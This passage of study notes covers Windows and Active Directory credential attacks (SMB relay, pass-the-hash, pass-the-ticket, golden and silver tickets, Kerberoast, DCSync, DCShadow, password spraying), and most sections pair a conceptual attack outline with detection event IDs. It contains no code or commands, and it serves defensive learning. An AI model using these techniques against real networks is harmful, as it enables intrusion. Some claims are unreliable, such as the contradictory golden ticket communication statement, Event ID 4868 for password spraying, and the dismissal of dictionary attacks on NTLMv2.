    2. **NTLMv2 Response:** Computed using `HMAC-MD5(NTLMv2 Hash, <BLOB, Server Challenge>)` and sent along with the BLOB.
        - **BLOB** includes a client challenge and a timestamp, among other data.
#### BLOB Structure
- The **BLOB** (Binary Large Object) in NTLMv2 contains:
    - BLOB signature (4 bytes)
    - Reserved (4 bytes)
    - Timestamp (8 bytes)
    - Client nonce (8 random bytes)
    - Unknown (4 bytes)
    - Target Information (variable length)
    - Unknown (4 bytes)
#### **Security Enhancements in NTLMv2**
- The response changes with every authentication due to the inclusion of a timestamp and client challenge, making it resistant to precomputed attacks.
- **Rainbow tables** are ineffective for NTLMv2 because the response cannot be reused or reversed to obtain the NT hash or password.
- **Dictionary attacks** are impractical since the key is a hash.
- The only feasible attack is **brute-forcing the HMAC key**.
- The NTLMv2 hash is specific to a particular server and username, preventing reuse in other contexts.

## SMB Relay Attacks
- **SMB Relay Attacks** exploit authentication attempts to gain unauthorized access to network systems.
- Attackers act as intermediaries to relay authentication credentials between clients and targets.
#### Attack Process
1. **Setup**:
    - The attacker selects a target machine and waits for an authentication attempt from a network machine.
2. **Relay**:
    - When a machine attempts to authenticate to the attacker, the attacker forwards the authentication request to the target.
    - The target generates a challenge and sends it back to the attacker.
3. **Challenge Response**:
    - The attacker then forwards the challenge to the machine initiating the connection.
    - The machine encrypts the challenge with its password hash and sends it back to the attacker.
    - The attacker sends the encrypted challenge to the target machine to authenticate itself.

**Important**
- **Administrative Privileges**: The attack is successful only if the authenticating user has administrative rights on the target machine.
- **Authentication Levels**: The target machine must have the "Network security: LAN Manager authentication level" set to either "Send LM & NTLM responses" or "Send NTLMv2 response only."

## Pass the Hash Attack
- **Pass the Hash (PtH) Attack:** Exploits NTLM hashes to gain unauthorized access without needing the plaintext password.
- **NTLM Hashes:** Stored in the Security Account Manager (SAM) database on local machines and in the NTDS.dit database on Domain Controllers.

**How It Works:**
1. **Hash Utilization:** Attackers obtain NTLM hashes and use them to authenticate to other systems without needing the actual password.
2. **Tool Usage:** Common tools include Metasploit’s `psexec` module and others like `smbexec.py` from the Impacket suite.

**Detection:**
1. **Traditional Methods:**
    - **Event IDs 7045 and 4697:** Detect new services created by tools like Metasploit that drop binaries.
    - **Service Behavior:** Monitor for the creation, start, and deletion of services and binaries on remote systems.

2. **Advanced Methods:**
    - **Avoidance of Disk Dropping:** Some tools avoid dropping files and use PowerShell commands or WMI for execution.
    - **WMI Events Logging:** Enable WMI event logging to detect attacks that don't create new services or drop files.

3. **NTLM Connection Monitoring:**
    - **Event ID 4624:** Indicates NTLM logons.
    - **Prior Interactive Logons:** Check for interactive logons (Events 4768, 4769, 4648, 4624) before NTLM connections to identify possible PtH attacks.

## Pass the Ticket Attack
- **Pass-the-Ticket (PtT) Attack:** Exploits Kerberos authentication by using stolen Kerberos tickets for unauthorized access, bypassing the need for passwords or hashes.
- **Kerberos Authentication Process:**
    1. **Initial Authentication:** User encrypts a timestamp with their key and sends it to the Key Distribution Center (KDC).
    2. **Ticket Granting Ticket (TGT):** KDC decrypts the timestamp, validates it, and issues a TGT encrypted with the ‘krbtgt’ key.
    3. **Service Ticket Request:** User requests service tickets using their TGT.
    4. **Service Ticket:** KDC sends a service ticket to the user, which is then used to authenticate to the target service.
    5. **Service Validation:** The target service decrypts the ticket and validates it.

**How It Works:**
1. **Ticket Extraction:** Attacker extracts a Kerberos TGT from a system's LSASS memory.
2. **Ticket Use:** The extracted TGT is imported to another system where it can be used to request Kerberos service tickets (TGS) and access network resources.

**Detection:**
1. **Endpoint Detection:**
    - **List Logon Sessions:** Use commands to list all logon sessions and associated IDs.
    - **Inspect Tickets:** Use tools like `klist` to list Kerberos tickets and identify any that don’t match the user associated with the session.
2. **Domain Controller Detection:**
    - **Monitor Events:**
        - **Event ID 4768:** A Kerberos authentication ticket (TGT) request.
        - **Event ID 4769:** A Kerberos service ticket request.
        - **Event ID 4770:** A Kerberos service ticket renewal.
    - **Look for Anomalies:** Identify TGS requests or TGT renewals from a user/computer that have no matching TGT requests.

#### Overpass the Hash Attack
- **Overpass the Hash (PtH/Pass the Key) Attack:** Combines elements of both Pass-the-Hash and Pass-the-Ticket attacks. It involves using an NTLM hash to obtain a Kerberos ticket, which can then be used to access network resources.
- **Kerberos Protocol:** The attacker uses the NTLM hash of a user account to request a Kerberos ticket from the KDC.

**How It Works:**
1. **Hash to Ticket:** The attacker uses an NTLM hash to request a Kerberos ticket (typically a TGT).
2. **Ticket Use:** The obtained Kerberos ticket can then be used to request service tickets (TGS) and access network resources.

**Detection:**
1. **Endpoint Detection:**
    - **Pass-the-Hash Indicators:** Check for evidence of a Pass-the-Hash attack (Event ID 4624 with Logon Type 9) on the source host.
2. **Domain Controller Detection:**
    - **Kerberos Events:** Monitor for Kerberos-related events:
        - **Event ID 4768:** TGT request.
        - **Event ID 4769:** TGS request.
    - **Log Correlation:** Look for TGT/TGS requests that are associated with a previously detected Pass-the-Hash attack.
3. **Traffic Analysis:**
    - **Encryption Anomalies:** Analyze traffic for anomalies, particularly requests encrypted with RC4, which is often used by attackers in these scenarios.

---
## Forged Kerberos Tickets

#### Forged Kerberos Tickets:
Attackers use forged Kerberos tickets to gain unauthorized access to network resources. The two most common types are Golden Tickets and Silver Tickets.
#### Golden Tickets
- **Golden Tickets:** Forged Kerberos TGTs (Ticket Granting Tickets) that can be used to request TGS (Service Tickets) for any service on any computer within the domain.
- **Requirements for Creation:**
    - Domain Name
    - Domain SID
    - Domain KRBTGT Account NTLM hash
    - User ID for impersonation
    - Domain Administrator or Domain Controller access to get the KRBTGT hash

**Communication:**
- No communication with the Domain Controller (DC) occurs when using Golden Tickets. The Golden Ticket is sent directly to the DC as part of a TGS request.

**Detection:**
1. **TGS Requests:** Look for TGS requests with no prior TGT requests within a reasonable timeframe.
2. **Event Anomalies:** Check for anomalies in Event IDs 4624, 4672, and 4634. Watch for unusual account names or domains.
3. **Ticket Validity:** Compare the ticket's MaxTicketAge with the StartTime and EndTime of the cached authentication ticket.
4. **Integrity Check Failures:** Check Event ID 4769 for status code 0x1F (Integrity check on decrypted field failed), which indicates potential Golden Ticket use.
5. **Non-Existing Users:** Identify suspicious tickets related to non-existent users.
6. **RC4 Encryption:** Look for tickets with RC4 encryption, which is unusual in modern environments.

#### Silver Tickets
- **Silver Tickets:** Forged Kerberos TGS tickets used for accessing a specific service on a specific server. No communication with the DC occurs during their use.
- **Requirements for Creation:**
    - Service account password hash (for user account services)
    - Computer account password hash (for computer-hosted services)

**Communication:**
- No communication with the DC occurs. The Silver Ticket is used directly to access the targeted service.

**Detection:**
1. **PAC Signature Check:** Detect invalid Privsvr signatures within Kerberos TGS tickets on the network. Silver Tickets often have invalid Privsvr signatures due to the lack of KRBTGT key access.
2. **Event Anomalies:** Look for anomalies in Event IDs 4624, 4672, and 4634 similar to Golden Ticket detection but with a focus on service-specific access.

## Kerberoast
Kerberoast requires identifying the Service Principal Name (SPN) associated with the target service account.
#### SPN Scanning
SPN scanning performs service discovery via LDAP queries to a Domain Controller, this way no connection to every IP on the network and no port scanning are required.

**Detection**
1. **Monitor Event 4769**: Look for users triggering a large number of Event ID 4769 (Kerberos ticket requests) within a short timeframe, especially if important services are being targeted.
2. **Check for RC4 Tickets**: Modern systems use AES encryption, so spotting Kerberos tickets with RC4 encryption may indicate an attack.

## DCSync Attack
DCSync is a technique where an attacker with elevated privileges (e.g., Domain Admin or Enterprise Admin) impersonates a Domain Controller (DC) and requests user password data from the target DC. This includes password hashes without the need for direct access to the NTDS.dit file or an interactive logon. The attack uses Active Directory replication protocols to pull password hashes over the network.

**Required Privileges for DCSync**
- Members of the `Administrators`, `Domain Admins`, or `Enterprise Admins` groups, as well as DC computer accounts, can perform DCSync.
- A normal domain user can also be delegated specific replication rights to carry out the attack:
    - Replicating Directory Changes
    - Replicating Directory Changes All
    - Replicating Directory Changes in Filtered Set (in some environments)

**Detection**
DCSync leverages AD replication protocols such as `GetNCChanges` through MS-DRSR (Microsoft Directory Replication Service Remote Protocol). Detecting DCSync involves monitoring for suspicious replication traffic from non-DC IP addresses.

### DCShadow
DCShadow is another sophisticated Active Directory attack where an attacker simulates the behavior of a Domain Controller to replicate malicious changes in the directory. Unlike DCSync, it can bypass security controls and avoid detection by common monitoring solutions. It uses Mimikatz and replicates objects stealthily.

**Detection of DCShadow**
- Monitor for API calls like `DrsAddEntry` or `DrsReplicaAdd` from non-DC machines.
- Analyze logs for unexpected changes in the Configuration partition or modifications in computer objects.
- Relevant Active Directory replication events to track:
    - Event ID 4928: A replica source naming context was established.
    - Event ID 4929: A replica source naming context was removed.

###  Password Spraying
Attackers attempt to log into multiple accounts by cycling through a small set of passwords (usually common or default ones) instead of attacking a single account with multiple passwords. This avoids triggering lockout policies and makes the attack harder to detect. Attackers typically target domain controllers or other machines on the domain, focusing on protocols like SMB or LDAP.
- **Detection**:
    - **SMB (Server Message Block)**: Password spraying against SMB on domain controllers typically generates Event ID 4625 ("Logon failure"). Since these logon failures occur across many accounts within a short time window, monitoring for multiple 4625 events can help detect such attacks.
    - **LDAP (Lightweight Directory Access Protocol)**: If the attack is carried out via LDAP, Event ID 4625 may not be triggered. Instead, Event ID 4771 (Kerberos pre-authentication failed) with **Failure Code 0x18** (bad password) may be logged if Kerberos logging is enabled.
    - **Workstations**: If password spraying targets workstations, Event ID 4868 (Audit logging must be enabled) will be generated.
